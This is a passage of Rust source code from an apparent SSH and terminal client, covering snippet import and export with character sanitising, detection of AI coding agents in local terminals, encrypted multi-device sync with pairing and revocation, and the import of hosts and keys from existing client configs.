        let name = src.file_name().ok_or_else(|| invalid("bad source path"))?;
        let canon_src = std::fs::canonicalize(src)?;
        if std::fs::canonicalize(dest)?.starts_with(&canon_src) {
            return Err(invalid("A folder can't be copied into itself"));
        }
        let mut target = dest.join(name);
        let mut k = 1;
        while target.symlink_metadata().is_ok() {
            target = PathBuf::from(crate::transfers::numbered(&dest.join(name).display().to_string(), k));
            k += 1;
        }
        copy_tree(src, &target, &mut count)?;
    }
    Ok(count)
}

/// Saves text (terminal output and the like) atomically, owner-only.
pub fn local_write_text(path: &str, content: &str) -> Result<()> {
    if path.trim().is_empty() {
        return Err(invalid("Choose where to save"));
    }
    crate::paths::write_private(Path::new(path), content.as_bytes())?;
    Ok(())
}

// ------------------------------------------------------------------ snippet files

const SNIPPETS_FORMAT: &str = "watermelon-snippets";
const SNIPPETS_MAX: usize = 5000;

#[derive(Serialize, Clone, Debug, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct SnippetFileEntry {
    pub name: String,
    pub command: String,
    pub description: String,
    pub tags: Vec<String>,
}

/// Writes the snippets (all of them, or the given ids) as
/// `{ "format": "watermelon-snippets", "version": 1, "snippets": [...] }`.
pub fn snippets_export_file(core: &Core, path: &str, ids: Option<Vec<String>>) -> Result<u32> {
    let list: Vec<SnippetFileEntry> = core
        .snippets()?
        .into_iter()
        .filter(|s| ids.as_ref().is_none_or(|ids| ids.contains(&s.id)))
        .map(|s| SnippetFileEntry { name: s.name, command: s.command, description: s.description, tags: s.tags })
        .collect();
    let doc = serde_json::json!({ "format": SNIPPETS_FORMAT, "version": 1, "snippets": list });
    crate::paths::write_private(Path::new(path), &serde_json::to_vec_pretty(&doc)?)?;
    Ok(list.len() as u32)
}

/// Drops control characters (C0, DEL, C1; tab and newline survive only when
/// `multiline`) and invisible or direction-changing characters, so an imported snippet
/// can't hide what it runs or inject terminal sequences.
fn clean_text(s: &str, multiline: bool) -> String {
    s.chars()
        .filter(|&c| {
            let cp = c as u32;
            let control = cp < 0x20 || cp == 0x7f || (0x80..0xa0).contains(&cp);
            let invisible = (0x200b..=0x200f).contains(&cp) || (0x202a..=0x202e).contains(&cp) || (0x2066..=0x2069).contains(&cp) || cp == 0xfeff;
            !invisible && (!control || (multiline && (c == '\t' || c == '\n')))
        })
        .collect()
}

/// Accepts the export format, any `{ "snippets": [...] }` object, or a bare array of
/// `{ name, command, description?, tags? }`. Entries without a name or command, or with
/// absurd sizes, are left out.
pub fn parse_snippets_file(text: &str) -> Result<Vec<SnippetFileEntry>> {
    let not_snippets = || invalid("That file doesn't contain snippets");
    let v: serde_json::Value = serde_json::from_str(text).map_err(|_| not_snippets())?;
    let items = match &v {
        serde_json::Value::Array(a) => a,
        serde_json::Value::Object(o) => match o.get("snippets") {
            Some(serde_json::Value::Array(a)) => a,
            _ => return Err(not_snippets()),
        },
        _ => return Err(not_snippets()),
    };
    if items.len() > SNIPPETS_MAX {
        return Err(invalid(format!("That file has more than {SNIPPETS_MAX} snippets")));
    }
    let text_of = |item: &serde_json::Value, key: &str| item.get(key).and_then(|x| x.as_str()).map(str::to_string);
    let mut out = Vec::new();
    for item in items {
        let name = clean_text(&text_of(item, "name").unwrap_or_default(), false).trim().to_string();
        let command = clean_text(&text_of(item, "command").unwrap_or_default(), true);
        let description = clean_text(&text_of(item, "description").unwrap_or_default(), true);
        if name.is_empty() || command.trim().is_empty() || name.chars().count() > 200 || command.len() > 64 * 1024 || description.len() > 8 * 1024 {
            continue;
        }
        let tags: Vec<String> = item
            .get("tags")
            .and_then(|t| t.as_array())
            .map(|a| a.iter().filter_map(|t| t.as_str()).map(|t| clean_text(t, false).trim().to_string()).filter(|t| !t.is_empty() && t.chars().count() <= 64).take(32).collect())
            .unwrap_or_default();
        out.push(SnippetFileEntry { name, command, description, tags });
    }
    Ok(out)
}

/// Adds the snippets of a file with fresh ids, skipping ones already here (same name and
/// command). One vault save. Returns how many were added.
pub fn snippets_import_file(core: &Core, path: &str) -> Result<u32> {
    let bytes = import::read_file_limited(Path::new(path), 32 * 1024 * 1024)?;
    let text = String::from_utf8(bytes).map_err(|_| invalid("That file isn't a text file"))?;
    let entries = parse_snippets_file(&text)?;
    core.mutate(|d| {
        let now = now_ms();
        let mut added = 0u32;
        for e in entries {
            let mut s = Snippet { id: new_id(), name: e.name, command: e.command, description: e.description, tags: e.tags, updated_at: now };
            if crate::validate::snippet(&mut s).is_err() || d.snippets.iter().any(|x| x.name == s.name && x.command == s.command) {
                continue;
            }
            d.snippets.push(s);
            added += 1;
        }
        Ok(added)
    })
}

// ------------------------------------------------------------------ AI agents

/// Detects agents in local terminals and derives their state. Call every ~2 s.
pub fn agents_tick(core: &Arc<Core>, prev: &mut HashMap<String, AgentSession>) -> Vec<AgentSession> {
    let roots = core.terminals.local_roots();
    let pids: Vec<u32> = roots.iter().map(|r| r.1).collect();
    let found = {
        let mut g = core.agent_detector.lock().unwrap();
        let det = g.get_or_insert_with(agents::AgentDetector::new);
        det.scan(&pids)
    };
    let now = now_ms();
    let mut out = Vec::new();
    for (sid, pid, last_output, cwd) in &roots {
        let quiet = last_output.elapsed();
        if let Some(a) = found.iter().find(|a| a.root_pid == *pid) {
            let state = if quiet < Duration::from_secs(3) || a.cpu_percent > 8.0 { "working" } else { "waiting" };
            let started = prev.get(sid).map(|p| p.started_at).unwrap_or(now);
            out.push(AgentSession {
                session_id: sid.clone(),
                kind: a.kind.clone(),
                display_name: a.display_name.clone(),
                state: state.into(),
                cwd: a.cwd.clone().or(cwd.clone()),
                pid: a.pid,
                cpu_percent: a.cpu_percent,
                memory_bytes: a.memory_bytes,
                started_at: started,
                last_activity: now - quiet.as_millis() as i64,
                title: None,
            });
        } else if let Some(p) = prev.get(sid)
            && (p.state != "finished" || now - p.last_activity < 10 * 60 * 1000)
        {
            // the agent exited: keep it as finished for a while
            let mut f = p.clone();
            if f.state != "finished" {
                f.state = "finished".into();
                f.last_activity = now;
                f.cpu_percent = 0.0;
            }
            out.push(f);
        }
    }
    prev.clear();
    for s in &out {
        prev.insert(s.session_id.clone(), s.clone());
    }
    out
}

/// Saves a pasted image privately and returns its path for the agent's prompt.
pub fn attach_image(core: &Core, data_b64: &str, ext: &str) -> Result<String> {
    use base64::Engine;
    let bytes = base64::engine::general_purpose::STANDARD.decode(data_b64.trim()).map_err(|_| invalid("Invalid image data"))?;
    if bytes.len() > 25 * 1024 * 1024 {
        return Err(invalid("The image is too large"));
    }
    let ext = match ext.to_lowercase().as_str() {
        "jpg" | "jpeg" => "jpg",
        "webp" => "webp",
        "gif" => "gif",
        _ => "png",
    };
    let dir = core.paths.private_tmp().join("attachments");
    std::fs::create_dir_all(&dir)?;
    crate::paths::restrict_dir(&dir)?;
    let path = dir.join(format!("image-{}.{ext}", &new_id()[..8]));
    crate::paths::write_private(&path, &bytes)?;
    Ok(path.display().to_string())
}

/// Removes attachments older than a day.
pub fn clean_attachments(core: &Core) {
    let dir = core.paths.private_tmp().join("attachments");
    if let Ok(rd) = std::fs::read_dir(dir) {
        for e in rd.flatten() {
            if e.metadata().ok().and_then(|m| m.modified().ok()).map(|t| t.elapsed().unwrap_or_default() > Duration::from_secs(86_400)).unwrap_or(false) {
                let _ = std::fs::remove_file(e.path());
            }
        }
    }
}

pub fn remember_project(core: &Core, path: &str, name: Option<String>, pinned: Option<bool>) -> Result<()> {
    core.update_settings(|s| {
        let now = now_ms();
        match s.agent_projects.iter_mut().find(|p| p.path == path) {
            Some(p) => {
                p.last_used = now;
                if let Some(n) = name.clone().filter(|n| !n.trim().is_empty()) {
                    p.name = n;
                }
                if let Some(pin) = pinned {
                    p.pinned = pin;
                }
            }
            None => s.agent_projects.push(AgentProject {
                path: path.into(),
                name: name.unwrap_or_else(|| Path::new(path).file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_else(|| path.into())),
                pinned: pinned.unwrap_or(false),
                last_used: now,
            }),
        }
        // keep pinned + 32 most recent
        s.agent_projects.sort_by(|a, b| b.pinned.cmp(&a.pinned).then(b.last_used.cmp(&a.last_used)));
        let mut unpinned = 0;
        s.agent_projects.retain(|p| {
            if p.pinned {
                true
            } else {
                unpinned += 1;
                unpinned <= 32
            }
        });
    })
}

pub fn forget_project(core: &Core, path: &str) -> Result<()> {
    core.update_settings(|s| s.agent_projects.retain(|p| p.path != path))
}

// ------------------------------------------------------------------ sync

#[derive(Serialize, Clone, Debug, Default)]
#[serde(rename_all = "camelCase")]
pub struct SyncStatus {
    pub settings: SyncSettings,
    /// Each with its fingerprint, who added it, and the key generation it writes with.
    pub devices: Vec<DeviceInfo>,
    pub this_device: String,
    /// This device belongs to a sync group.
    pub has_key: bool,
    /// Another device revoked this one: it doesn't sync until it leaves and joins again.
    pub removed: bool,
    /// The name of the device that did.
    pub removed_by: Option<String>,
    /// This device's fingerprint.
    pub fingerprint: Option<String>,
    /// The sync key generation this device has. A device whose `epoch` is lower hasn't
    /// picked up the latest key yet.
    pub epoch: u64,
    /// This device knows of a newer key it doesn't have yet, so it shares nothing for now.
    pub waiting: bool,
}

pub fn sync_status(core: &Core) -> Result<SyncStatus> {
    let s = core.settings();
    let me = this_device(core);
    core.read(|d| {
        let st = d.sync.as_ref();
        SyncStatus {
            settings: s.sync.clone(),
            devices: if st.is_some() { d.devices.clone() } else { vec![me.clone()] },
            this_device: me.id.clone(),
            has_key: st.is_some(),
            removed: st.is_some_and(|x| x.removed()),
            removed_by: st.and_then(|x| x.removed_by().map(str::to_string)),
            fingerprint: st.map(|x| x.fingerprint()),
            epoch: st.map(|x| x.epoch()).unwrap_or(0),
            waiting: st.is_some_and(|x| x.holding()),
        }
    })
}

/// This device as other devices see it. Not to be called under the vault lock.
fn this_device(core: &Core) -> DeviceInfo {
    let s = core.settings();
    let id = core.read(|d| d.sync.as_ref().map(|st| st.device_id().to_string())).ok().flatten().unwrap_or(s.device_id);
    DeviceInfo { id, name: s.device_name, platform: std::env::consts::OS.into(), app_version: crate::version().into(), last_seen: now_ms(), ..Default::default() }
}

fn foreign_group_error() -> Error {
    invalid("That folder already holds a sync started on another device. To use it, pair this device: on a device that syncs, choose Add a device; here, choose Join an existing sync (Sync & devices) with the same folder.")
}

fn removed_error(by: Option<&str>) -> Error {
    let who = by.map(|n| format!("“{n}”")).unwrap_or_else(|| "Another device".into());
    invalid(format!(
        "{who} removed this device from sync. Everything stays on this device. To sync again, choose Leave this sync, then join again from a device that syncs."
    ))
}

fn lock_sync(core: &Core) -> std::sync::MutexGuard<'_, ()> {
    core.sync_lock.lock().unwrap_or_else(std::sync::PoisonError::into_inner)
}

/// Starts a sync group with this device as its only member: when sync is turned on, or
/// on the first sync after an upgrade from the old sync format (whose key is dropped:
/// devices pair again). The caller holds `sync_lock`.
fn create_group(core: &Core, folder: &Path) -> Result<()> {
    // Membership is only kept by a vault in the current format, saved by this process.
    core.vault_check_current()?;
    if sync::folder_has_other_group(folder, None)? {
        return Err(foreign_group_error());
    }
    let s = core.settings();
    let st = sync::SyncState::create(&s.device_name);
    let id = st.device_id().to_string();
    core.mutate_quiet(|d| {
        d.sync = Some(st);
        Ok(())
    })?;
    // A new id for the new membership, so a device revoked once comes back as a new one.
    core.update_settings(|x| {
        x.device_id = id.clone();
        x.sync.last_sync = None;
    })?;
    sync::remove_legacy_snapshot(folder, &s.device_id);
    Ok(())
}

pub fn sync_configure(core: &Core, enabled: bool, folder: Option<String>, what: Option<SyncWhat>) -> Result<SyncStatus> {
    if enabled {
        let f = folder.clone().or(core.settings().sync.folder_path).ok_or_else(|| invalid("Choose the folder to sync through"))?;
        let f = PathBuf::from(f);
        if !f.is_dir() {
            return Err(invalid("That folder doesn't exist"));
        }
        let _sync = lock_sync(core);
        match core.read(|d| d.sync.as_ref().map(|s| s.group_id().to_string()))? {
            Some(g) => {
                if sync::folder_has_other_group(&f, Some(&g))? {
                    return Err(foreign_group_error());
                }
            }
            None => create_group(core, &f)?,
        }
    }
    core.update_settings(|s| {
        s.sync.enabled = enabled;
        if folder.is_some() {
            s.sync.folder_path = folder.clone();
        }
        if let Some(w) = what.clone() {
            s.sync.what = w;
        }
        s.sync.backend = "folder".into();
    })?;
    sync_status(core)
}

/// Message of the error returned while another sync is still running.
pub const SYNC_BUSY: &str = "A sync is already running";

pub fn sync_now(core: &Core) -> Result<sync::MergeReport> {
    // One run at a time (the timer and the "Sync now" button can overlap).
    let _running = match core.sync_lock.try_lock() {
        Ok(g) => g,
        Err(std::sync::TryLockError::Poisoned(p)) => p.into_inner(),
        Err(std::sync::TryLockError::WouldBlock) => return Err(Error::Other(SYNC_BUSY.into())),
    };
    sync_round(core)
}

/// One sync. The caller holds `sync_lock`: everything that changes the sync state does,
/// so working on a copy of it outside the vault lock loses nothing.
fn sync_round(core: &Core) -> Result<sync::MergeReport> {
    let s = core.settings();
    if !s.sync.enabled {
        return Err(invalid("Sync is off"));
    }
    let folder = PathBuf::from(s.sync.folder_path.clone().ok_or_else(|| invalid("No sync folder"))?);
    // A session still in the old vault format (or opened without the writer lock) can't
    // keep what sync changes: it doesn't sync at all.
    core.vault_check_current()?;
    if core.read(|d| d.sync.is_none())? {
        create_group(core, &folder)?;
    }
    let mut st = core.read(|d| d.sync.clone())?.ok_or_else(|| invalid("Sync isn't set up on this device"))?;
    if st.removed() {
        return Err(removed_error(st.removed_by()));
    }
    // Reading and checking the folder (rosters, signatures, decryption) happens on the
    // copy, outside the vault lock.
    let fetched = sync::fetch(&folder, &mut st)?;
    if st.removed() {
        let by = st.removed_by().map(str::to_string);
        // This device's files are of no use to anyone now.
        sync::remove_device_files(&folder, st.device_id());
        core.mutate_quiet(|d| {
            d.sync = Some(st);
            Ok(())
        })?;
        return Err(removed_error(by.as_deref()));
    }
    let me = this_device(core);
    let what = s.sync.what.clone();
    let (report, out) = core.mutate_quiet(move |d| {
        d.sync = Some(st);
        sync::apply(d, fetched, &what, &me)
    })?;
    // Only a real change reloads the UI (a reload counts as activity for auto-lock).
    if report.changed {
        core.emit(Event::LibraryChanged);
    }
    // A device another device added: say so on every device, so one the user didn't add
    // doesn't go unnoticed.
    for n in &report.new_devices {
        let by = n.added_by.as_deref().map(|b| format!(" by “{b}”")).unwrap_or_default();
        let via = n.via.as_deref().map(|v| format!(" (this device heard of it from “{v}”)")).unwrap_or_default();
        let variant = match (&n.added_by, &n.via) {
            (Some(_), Some(_)) => "bodyByVia",
            (Some(_), None) => "bodyBy",
            (None, Some(_)) => "bodyVia",
            (None, None) => "body",
        };
        let (added_by, heard_via) = (n.added_by.clone().unwrap_or_default(), n.via.clone().unwrap_or_default());
        core.emit(Event::Notify {
            title: "A device joined your sync".into(),
            body: format!("“{}” ({}) was added{by}{via}. If you don't know it, revoke it in Sync & devices.", n.name, n.fingerprint),
            kind: "warning".into(),
            tr: Texts::new().with("title", "core.sync.deviceJoined.title", &[]).with(
                "body",
                &format!("core.sync.deviceJoined.{variant}"),
                &[("name", &n.name), ("fingerprint", &n.fingerprint), ("by", &added_by), ("via", &heard_via)],
            ),
        });
    }
    sync::publish(&folder, &out)?;
    core.update_settings(|x| x.sync.last_sync = Some(now_ms()))?;
    Ok(report)
}

#[derive(Serialize, Clone, Debug, Default)]
#[serde(rename_all = "camelCase")]
pub struct PairResult {
    /// The name of the device that was added.
    pub name: String,
}

const PAIR_POLL: Duration = Duration::from_secs(2);

fn crowded_error() -> Error {
    invalid("More than one device asked to join with this code, so none was added: someone else may have seen it. Show a new code.")
}

/// Adds a device to this sync. After the master password, the pairing code is shown in
/// the secure window while the folder is watched for the new device's request (as long as
/// that window stays open). The request is confirmed in the secure window, by name and the
/// code both devices show, before the device gets the group key. More than one request
/// for the code is refused. Nothing secret reaches the caller.
pub async fn sync_pair(core: &Arc<Core>) -> Result<PairResult> {
    let s = core.settings();
    if !s.sync.enabled {
        return Err(invalid("Turn on sync first"));
    }
    let folder = PathBuf::from(s.sync.folder_path.clone().ok_or_else(|| invalid("No sync folder"))?);
    core.vault_check_current()?;
    // Sets up the group on a first sync, and puts the current roster in the folder.
    let c = core.clone();
    match tokio::task::spawn_blocking(move || sync_now(&c)).await.map_err(|e| Error::Other(e.to_string()))? {
        Err(e) if e.to_string() != SYNC_BUSY => return Err(e),
        _ => {}
    }
    core.confirm_master_password(Said::new("core.vault.reason.syncPairing", &[], "Show a code to add a device to sync.")).await?;
    let invite = Arc::new(core.read(|d| d.sync.as_ref().map(|st| st.invite()))?.ok_or_else(|| invalid("Sync isn't set up on this device"))?);
    let requests = |invite: Arc<sync::Invite>, folder: PathBuf| async move {
        tokio::task::spawn_blocking(move || invite.requests(&folder)).await.map_err(|e| Error::Other(e.to_string()))?
    };

    let session = core.prompts.session(core.sink.as_ref());
    let view = crate::prompts::SecretView {
        title: "Add a device to sync".into(),
        message: "On the new device, open Sync & devices, choose Join an existing sync, pick the same synced folder and type this code. Keep this window open: when the new device asks to join, you confirm it here.".into(),
        secret: invite.code.clone(),
        qr_svg: Some(sync::qr_svg(&invite.code)),
        ack_label: None,
        tr: Texts::new().with("title", "core.sync.pair.title", &[]).with("message", "core.sync.pair.message", &[]),
    };
    let waiting = async {
        loop {
            tokio::time::sleep(PAIR_POLL).await;
            if let Ok(found) = requests(invite.clone(), folder.clone()).await
                && !found.is_empty()
            {
                return found;
            }
        }
    };
    // Closing the code window (or its time running out) ends the pairing.
    let found = tokio::select! {
        _ = session.show_secret(view) => None,
        c = waiting => Some(c),
    };
    drop(session);
    let mut found = found.ok_or(Error::Cancelled)?;
    if found.len() > 1 {
        found.iter().for_each(|c| c.remove());
        return Err(crowded_error());
    }
    let candidate = found.remove(0);
    let name = candidate.name().to_string();
    let answer = core
        .prompts
        .ask_choice(
            core.sink.as_ref(),
            crate::prompts::ChoicePrompt {
                prompt_id: String::new(),
                title: format!("Add “{name}” to sync?"),
                message: format!(
                    "Add it only if the new device shows this same code: {}. It will read everything this device syncs, saved passwords and the private keys you chose included.",
                    candidate.compare_code
                ),
                choices: vec![
                    crate::prompts::Choice { id: "add".into(), label: "Add device".into(), primary: true, danger: false },
                    crate::prompts::Choice { id: "cancel".into(), label: "Don't add".into(), primary: false, danger: false },
                ],
                default_choice: "cancel".into(),
                secure: true,
                tr: Texts::new()
                    .with("title", "core.sync.addDevice.title", &[("name", &name)])
                    .with("message", "core.sync.addDevice.message", &[("code", &candidate.compare_code)])
                    .with("choice.add", "core.sync.addDevice.add", &[])
                    .with("choice.cancel", "core.sync.addDevice.cancel", &[]),
            },
        )
        .await;
    if answer != "add" {
        candidate.remove();
        return Err(Error::Cancelled);
    }
    // A second request that arrived while the user was looking: refuse both.
    let now = requests(invite.clone(), folder.clone()).await.unwrap_or_default();
    if now.len() > 1 {
        now.iter().for_each(|c| c.remove());
        return Err(crowded_error());
    }
    let c = core.clone();
    tokio::task::spawn_blocking(move || -> Result<()> {
        let _sync = lock_sync(&c);
        let res = c.mutate_quiet(|d| d.sync.as_mut().ok_or_else(|| invalid("Sync isn't set up on this device"))?.admit(&candidate));
        candidate.remove();
        res?;
        // Writes the roster with the new device's key box entry.
        sync_round(&c).map(|_| ())
    })
    .await
    .map_err(|e| Error::Other(e.to_string()))??;
    Ok(PairResult { name })
}

/// Joins the sync in `folder` (chosen in the main window). The pairing code is typed in
/// the secure window; this device then shows the code to compare there until the inviting
/// device admits it, and accepts only a roster signed by the key the code names. Any
/// earlier membership of this device is left (its files deleted from its folder).
pub async fn sync_join(core: &Arc<Core>, folder: &str) -> Result<sync::MergeReport> {
    let folder_text = folder.to_string();
    let folder = PathBuf::from(folder);
    if !folder.is_dir() {
        return Err(invalid("That folder doesn't exist"));
    }
    // Before the code is asked for: the membership must be kept once made.
    core.vault_check_current()?;
    let me = this_device(core);
    let mut message = Said::new("core.sync.join.message", &[], "On a device that already syncs, open Sync & devices and choose Add a device. Type the code it shows.");
    let joining = loop {
        let prompt = crate::prompts::TextPrompt {
            title: "Join an existing sync".into(),
            message: message.text.clone(),
            label: "Pairing code".into(),
            placeholder: "XXXXXX-XXXXXX-XXXXXX-XXXXXX-XXXXXX-XXXXXX-XXXXXX".into(),
            secret: false,
            tr: Texts::new().with("title", "core.sync.join.title", &[]).said("message", Some(&message)).with("label", "core.sync.join.label", &[]),
        };
        let code = core.prompts.ask_text(core.sink.as_ref(), prompt).await.ok_or(Error::Cancelled)?;
        let (f, m) = (folder.clone(), me.clone());
        match tokio::task::spawn_blocking(move || sync::start_join(&f, &code, &m)).await.map_err(|e| Error::Other(e.to_string()))? {
            Ok(j) => break Arc::new(j),
            Err(Error::Invalid(e)) => message = Said::new("core.sync.join.retry", &[("error", &e)], format!("{e}. Check the code and type it again.")),
            Err(e) => return Err(e),
        }
    };

    let session = core.prompts.session(core.sink.as_ref());
    let view = crate::prompts::SecretView {
        title: "Waiting for the other device".into(),
        message: "Check that the device that showed the code shows this same code, then choose Add device there. This window closes by itself when it is done; closing it stops joining.".into(),
        secret: Zeroizing::new(joining.compare_code.clone()),
        qr_svg: None,
        ack_label: None,
        tr: Texts::new().with("title", "core.sync.waiting.title", &[]).with("message", "core.sync.waiting.message", &[]),
    };
    let waiting = async {
        loop {
            tokio::time::sleep(PAIR_POLL).await;
            let j = joining.clone();
            match tokio::task::spawn_blocking(move || j.poll()).await {
                Ok(Ok(Some(st))) => return Ok(st),
                Ok(Err(e)) => return Err(e),
                _ => {}
            }
        }
    };
    let state = tokio::select! {
        _ = session.show_secret(view) => None,
        r = waiting => Some(r),
    };
    drop(session);
    let state = state.ok_or(Error::Cancelled)??;

    let c = core.clone();
    let report = tokio::task::spawn_blocking(move || {
        let _sync = lock_sync(&c);
        let before = c.settings();
        let id = state.device_id().to_string();
        let previous = c.mutate_quiet(|d| Ok(d.sync.replace(state)))?;
        // The previous membership (another group, or this one before being revoked) is
        // over: its files go.
        if let (Some(old), Some(old_folder)) = (previous, &before.sync.folder_path) {
            sync::remove_device_files(Path::new(old_folder), old.device_id());
        }
        c.update_settings(|s| {
            s.device_id = id.clone();
            s.sync.enabled = true;
            s.sync.backend = "folder".into();
            s.sync.folder_path = Some(folder_text.clone());
            s.sync.last_sync = None;
        })?;
        sync::remove_legacy_snapshot(&folder, &before.device_id);
        sync_round(&c)
    })
    .await
    .map_err(|e| Error::Other(e.to_string()))?;
    // Dropping the last handle deletes the join request.
    drop(joining);
    report
}

/// Leaves the sync group: this device's files are deleted from the folder and its
/// membership is forgotten (it can start a new sync or join one). What was synced stays.
pub fn sync_leave(core: &Core) -> Result<()> {
    let _sync = lock_sync(core);
    let s = core.settings();
    let me = this_device(core);
    // First the farewell: a roster revoking this device, so the others start a new epoch
    // without it (they would otherwise keep boxing keys for it). Then forget it here.
    let current = core.read(|d| d.sync.clone())?;
    let mut unannounced = false;
    if let Some(st) = current.as_ref().filter(|st| !st.removed()) {
        match s.sync.folder_path.as_deref().map(|f| sync::leave(Path::new(f), st)) {
            Some(Ok(())) => {}
            Some(Err(e)) => {
                log::warn!("could not tell the other devices that this one left: {e}");
                unannounced = true;
            }
            None => unannounced = true,
        }
    }
    core.mutate_quiet(|d| {
        d.sync = None;
        d.devices = vec![DeviceInfo { id: s.device_id.clone(), ..me.clone() }];
        Ok(())
    })?;
    if let (Some(st), Some(folder)) = (current.as_ref().filter(|st| st.removed()), &s.sync.folder_path) {
        sync::remove_device_files(Path::new(folder), st.device_id());
    }
    if unannounced {
        core.emit(Event::Notify {
            title: "Left the sync on this device only".into(),
            body: "The sync folder couldn't be reached, so your other devices still count this one. Revoke it on one of them.".into(),
            kind: "warning".into(),
            tr: Texts::new().with("title", "core.sync.leftLocally.title", &[]).with("body", "core.sync.leftLocally.body", &[]),
        });
    }
    core.update_settings(|x| {
        x.sync.enabled = false;
        x.sync.last_sync = None;
    })
}

/// Revokes a device (with `include_added`, also the devices it added): they leave the
/// roster, and a new group key, boxed for the other devices only, takes over. They switch
/// to it on their next sync, by themselves.
pub fn device_revoke(core: &Core, id: &str, include_added: bool) -> Result<()> {
    let _sync = lock_sync(core);
    core.vault_check_current()?;
    let names = core.mutate_quiet(|d| {
        let gone = d.sync.as_mut().ok_or_else(|| invalid("Sync isn't set up on this device"))?.revoke(id, include_added)?;
        let mut names = Vec::new();
        for g in &gone {
            if let Some(x) = d.devices.iter_mut().find(|x| &x.id == g) {
                x.revoked = true;
                names.push(format!("“{}”", x.name));
            }
        }
        Ok((gone, names))
    })?;
    let (gone, names) = names;
    let s = core.settings();
    // The new roster goes out right away when sync is on, otherwise on the next sync.
    let published = if s.sync.enabled { sync_round(core).map(|_| ()) } else { Ok(()) };
    if let Some(folder) = &s.sync.folder_path {
        for g in &gone {
            sync::remove_device_files(Path::new(folder), g);
        }
    }
    let who = if names.is_empty() { "The device".to_string() } else { names.join(", ") };
    let mut body = format!(
        "{who} can't read anything synced from now on, and nothing {} writes is merged. Once every device shows the new key in Sync & devices, change the passwords and rotate the keys {} held.",
        if gone.len() == 1 { "it" } else { "they" },
        if gone.len() == 1 { "it" } else { "they" },
    );
    if let Err(e) = &published {
        body.push_str(&format!(" The change goes out with the next sync ({e})."));
    }
    let count = gone.len().to_string();
    let mut tr = Texts::new().with("title", "core.sync.revoked.title", &[("count", &count)]);
    if !names.is_empty() {
        let who = names.join(", ");
        tr = match &published {
            Ok(_) => tr.with("body", "core.sync.revoked.body", &[("count", &count), ("who", &who)]),
            Err(e) => tr.with("body", "core.sync.revoked.bodyPending", &[("count", &count), ("who", &who), ("error", &e.to_string())]),
        };
    }
    core.emit(Event::Notify { title: if gone.len() == 1 { "Device revoked" } else { "Devices revoked" }.into(), body, kind: if published.is_ok() { "success" } else { "warning" }.into(), tr });
    Ok(())
}

/// Deletes this device's encrypted file from the sync folder (offered when sync is turned
/// off). Returns whether there was one.
pub fn sync_remove_snapshot(core: &Core) -> Result<bool> {
    let s = core.settings();
    let Some(folder) = s.sync.folder_path else { return Ok(false) };
    let id = core.read(|d| d.sync.as_ref().map(|st| st.device_id().to_string()))?.unwrap_or(s.device_id);
    match std::fs::remove_file(sync::snapshot_path(Path::new(&folder), &id)?) {
        Ok(()) => Ok(true),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(false),
        Err(e) => Err(e.into()),
    }
}

pub fn device_rename(core: &Core, name: &str) -> Result<()> {
    if name.trim().is_empty() {
        return Err(invalid("The name can't be empty"));
    }
    core.update_settings(|s| s.device_name = name.trim().to_string())
}

// ------------------------------------------------------------------ import & backup

#[derive(Deserialize, Clone, Debug, Default)]
#[serde(rename_all = "camelCase", default)]
pub struct ImportSelection {
    pub ssh_config_aliases: Vec<String>,
    pub known_hosts: bool,
    pub key_paths: Vec<String>,
    pub putty: bool,
    pub filezilla: bool,
}

#[derive(Serialize, Clone, Debug, Default)]
#[serde(rename_all = "camelCase")]
pub struct ImportReport {
    pub hosts_added: usize,
    pub keys_added: usize,
    pub known_hosts_added: usize,
    /// Records left out, with the reason.
    pub skipped: Vec<String>,
    /// What changed on the way in (settings turned off, hosts archived…).
    pub notes: Vec<String>,
}

/// Biggest backup file read. Far above any real vault, small enough to hold in memory.
const MAX_BACKUP_FILE: u64 = 256 * 1024 * 1024;

pub async fn import_apply(core: &Arc<Core>, sel: ImportSelection) -> Result<ImportReport> {
    let mut report = ImportReport::default();
    // keys first, so imported hosts can point at them (by crate::paths::same_file_key)
    let mut key_by_path: HashMap<String, Id> = HashMap::new();
    for p in &sel.key_paths {
        match key_import_file(core, p, None).await {
            Ok(r) => {
                report.keys_added += 1;
                key_by_path.insert(crate::paths::same_file_key(p), r.id);
            }
            Err(Error::Invalid(m)) if m.contains("already in the vault") => {
                report.skipped.push(format!("{p}: already imported"));
            }
            Err(e) => report.skipped.push(format!("{p}: {e}")),
        }
    }
    // A key already in the vault, which the import offers unticked, still serves the hosts
    // whose IdentityFile is the file it came from.
    let in_vault = core.read(|d| d.keys.iter().filter_map(|k| Some((k.source_path.clone()?, k.id.clone()))).collect::<Vec<_>>())?;
    for (path, id) in in_vault {
        key_by_path.entry(crate::paths::same_file_key(&path)).or_insert(id);
    }
    let existing = core.read(|d| d.hosts.clone())?;
    // Reading and parsing the files is blocking work, and a large config takes a moment.
    let (mut new_hosts, new_tunnels, host_keys) = tokio::task::spawn_blocking(move || {
        let paths = import::ImportPaths::detect();
        let mut new_hosts = Vec::new();
        let mut new_tunnels = Vec::new();
        if !sel.ssh_config_aliases.is_empty() {
            let parsed = crate::sshconfig::parse_file(&paths.ssh_config).unwrap_or_default();
            let chosen: Vec<_> = parsed.into_iter().filter(|h| sel.ssh_config_aliases.contains(&h.alias)).collect();
            let hosts = import::hosts_from_ssh_config(&chosen, &existing);
            new_tunnels = import::tunnels_from_ssh_config(&chosen, &hosts);
            new_hosts.extend(hosts);
        }
        if sel.putty {
            new_hosts.extend(import::hosts_from_putty_dir(&paths.putty_sessions));
        }
        if sel.filezilla {
            new_hosts.extend(import::hosts_from_filezilla());
        }
        let host_keys = if sel.known_hosts { import::known_hosts_from_file(&paths.known_hosts) } else { Vec::new() };
        (new_hosts, new_tunnels, host_keys)
    })
    .await
    .map_err(|e| Error::Other(e.to_string()))?;
    link_identity_files(&mut new_hosts, &key_by_path);
    // These sources have no archived hosts of their own: every archived one is the
    // importer's doing (a proxy it couldn't bring along).
    let archived: HashSet<Id> = new_hosts.iter().filter(|h| h.archived).map(|h| h.id.clone()).collect();
    // These files are the user's own client configs, so their settings (ForwardAgent…)
    // are kept; every record is still checked.
    core.mutate(|d| {
        add_imported_hosts(d, Vec::new(), new_hosts, new_tunnels, false, &archived, &mut report);
        add_host_keys(d, host_keys, "known_hosts", &mut report);
        Ok(())
    })?;
    core.update_settings(|s| s.onboarded = true)?;
    Ok(report)
}

/// Points each host at the vault key that its `IdentityFile` notes name, by the file the
